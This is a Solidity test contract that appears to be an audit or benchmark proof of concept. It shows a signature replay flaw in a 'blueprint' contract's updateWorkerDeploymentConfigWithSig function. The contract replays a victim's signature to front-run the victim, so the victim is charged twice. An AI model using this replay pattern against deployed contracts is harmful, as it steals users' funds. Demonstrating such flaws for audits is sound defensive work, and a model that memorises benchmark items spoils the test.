// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_11_L03_r1 is ExhibitHarness {
    address victim;
    address attacker;
    uint256 constant COST = 100e18;
    bytes32 constant PROJ = bytes32(uint256(0x1234));
    string constant PROPOSAL = "proposal";
    string constant SERVER = "server";
    string constant UPDATED = "updatedConfig";
    string constant SIG_SERVER = "app.crestal.network";

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);

        victim = vm.addr(0xB0B);
        attacker = vm.addr(0xA77AC4);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _setup();
        bytes32 requestID = _createAgentAndPickup();
        bytes memory sig = _signUpdate();

        uint256 balBefore = mockToken.balanceOf(victim);

        // Attacker front-runs with the victim's signature.
        vm.prank(attacker);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), PROJ, requestID, UPDATED, sig
        );

        // Victim's original transaction also succeeds (signature not consumed).
        vm.prank(victim);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), PROJ, requestID, UPDATED, sig
        );

        uint256 balAfter = mockToken.balanceOf(victim);
        assertEq(balBefore - balAfter, 2 * COST, "victim should be charged twice");
    }

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), COST);
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createAgentAndPickup() private returns (bytes32 requestID) {
        vm.prank(victim);
        requestID = blueprint.createAgentWithToken(
            PROJ, PROPOSAL, address(0), SERVER, address(mockToken)
        );
        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(PROJ, requestID);
    }

    function _signUpdate() private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(PROJ, UPDATED, SIG_SERVER);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xB0B, digest);
        return abi.encodePacked(r, s, v);
    }
}
